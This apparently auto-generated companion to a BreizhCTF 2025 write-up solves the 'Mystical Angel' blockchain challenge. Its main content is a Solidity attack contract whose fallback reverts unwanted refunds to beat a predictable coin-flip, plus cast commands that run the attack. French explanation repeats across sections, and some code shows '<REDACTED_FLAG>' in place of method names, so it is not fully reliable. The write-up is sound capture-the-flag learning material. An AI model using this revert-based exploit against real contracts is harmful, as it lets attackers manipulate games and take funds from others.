# Mystical Angel - K.L.M

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5CD54AB3FBD6E84E`
> Repository: BreizhCTF/breizhctf-2025
> Original path: blockchain/mystical-angel/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/blockchain/mystical-angel/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

Ce contrat est une simulation d'un jeu similaire à un pile ou face avec un ange (?). Notre but est de remplir la condition "isSolved()", pour ce faire, nous remarquons que nous devons appeler la fonction : Afin d'obtenir 10 blessings, nous nous intéressons à la partie du code suivante:

## Concept

Ce contrat est une simulation d'un jeu similaire à un pile ou face avec un ange (?). Notre but est de remplir la condition "isSolved()", pour ce faire, nous remarquons que nous devons appeler la fonction : Afin d'obtenir 10 blessings, nous nous intéressons à la partie du code suivante:

## Objective

Reproduce the documented solution for Mystical Angel - K.L.M and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Contrat
- Contrat (command 2)
- Solve
- Solve (command 2)

## Phases

### analysis: Contrat

Ce contrat est une simulation d'un jeu similaire à un pile ou face avec un ange (?). Notre but est de remplir la condition "isSolved()", pour ce faire, nous remarquons que nous devons appeler la fonction : Afin d'obtenir 10 blessings, nous nous intéressons à la partie du code suivante:

Documented artifact:
function ascend() public payable {
        require(blessings[msg.sender] >= 10,"You have not proved your worthiness :((");
        solved = true;
    }

### analysis: Contrat (command 2)

Ce contrat est une simulation d'un jeu similaire à un pile ou face avec un ange (?). Notre but est de remplir la condition "isSolved()", pour ce faire, nous remarquons que nous devons appeler la fonction : Afin d'obtenir 10 blessings, nous nous intéressons à la partie du code suivante:

Documented artifact:
function Blessing() public payable {
    require(msg.value == 1 ether, "You must pay the right to get your blessing");
    uint256 randomNumber = uint256(keccak256(abi.encodePacked(seed, msg.sender, block.prevrandao, block.timestamp)));
    uint256 AngelNumber = randomNumber % 2;

    if (AngelNumber == 1) {
        (bool sent, ) = msg.sender.<REDACTED_FLAG>("");
        require(sent, "Failed to send Ether");
        blessings[msg.sender] += 1;
    }

    if (AngelNumber == 0) {
        (bool sent, ) = msg.sender.<REDACTED_FLAG>("");
        require(sent, "Failed to send Ether");
        blessings[msg.sender] = 0;
    }
}

### exploitation: Solve

Une manière simple de réussir à obtenir uniquement des bonnes conditions viserait à ne jamais rentrer dans l'instruction : blessings[msg.sender] = 0; et pour ça nous pouvons utiliser une petite astuce : Rejeter tout envoi de fonds qui n'est pas égal à 1 ether. Mais comment on fait K.L.M ? Comme ça ! Maintenant on écris un contrat d'attaque (dispo dans le dossier sous le nom attack.sol): Maintenant il ne reste plus qu'à le déployer, exporter nos variables d'environnement sous la forme : \$ATK = a

Documented artifact:
fallback() payable external{
        if (msg.value != 1 ether){
            revert();
        }
    }

### exploitation: Solve (command 2)

Une manière simple de réussir à obtenir uniquement des bonnes conditions viserait à ne jamais rentrer dans l'instruction : blessings[msg.sender] = 0; et pour ça nous pouvons utiliser une petite astuce : Rejeter tout envoi de fonds qui n'est pas égal à 1 ether. Mais comment on fait K.L.M ? Comme ça ! Maintenant on écris un contrat d'attaque (dispo dans le dossier sous le nom attack.sol): Maintenant il ne reste plus qu'à le déployer, exporter nos variables d'environnement sous la forme : \$ATK = a

Documented artifact:
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

interface mysticalAngel{
     function Blessing() external payable;
     function ascend() external payable;
}

contract Attack {

    mysticalAngel public angel;

    function setTarget(address _angel) public {
        angel = mysticalAngel(_angel);
    }

    function attack() public payable {
        angel.<REDACTED_FLAG>();
    }

    function win() public {
        angel.ascend();
    }

    fallback() payable external{
        if (msg.value != 1 ether){
            revert();
        }
    }
}

### exploitation: Solve (command 3)

Une manière simple de réussir à obtenir uniquement des bonnes conditions viserait à ne jamais rentrer dans l'instruction : blessings[msg.sender] = 0; et pour ça nous pouvons utiliser une petite astuce : Rejeter tout envoi de fonds qui n'est pas égal à 1 ether. Mais comment on fait K.L.M ? Comme ça ! Maintenant on écris un contrat d'attaque (dispo dans le dossier sous le nom attack.sol): Maintenant il ne reste plus qu'à le déployer, exporter nos variables d'environnement sous la forme : \$ATK = a

```bash
cast send $ATK "setTarget(address)" $TAR -r $RPC --private-key $PK
cast send $ATK "attack()" -r $RPC --private-key $PK --value 1ether # pour envoyer 1 ether au contrat pour pouvoir call la fonction, si ce n'est pas bon, il faut réessayer.

cast b $ATK -r $RPC # par exemple ici ce n'était pas bon.
0

cast send $ATK "attack()" -r $RPC --private-key $PK --value 1ether
cast b $ATK -r $RPC
1000000000000000000 # ça a fonctionné

cast send $ATK "attack()" -r $RPC --private-key $PK # à répeter autant de fois que nécessaire

cast call $TAR "blessings(address)(uint256)" $ATK -r $RPC
13 # supérieur à 10, on est bon !
```

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `blockchain/mystical-angel/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/blockchain/mystical-angel/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
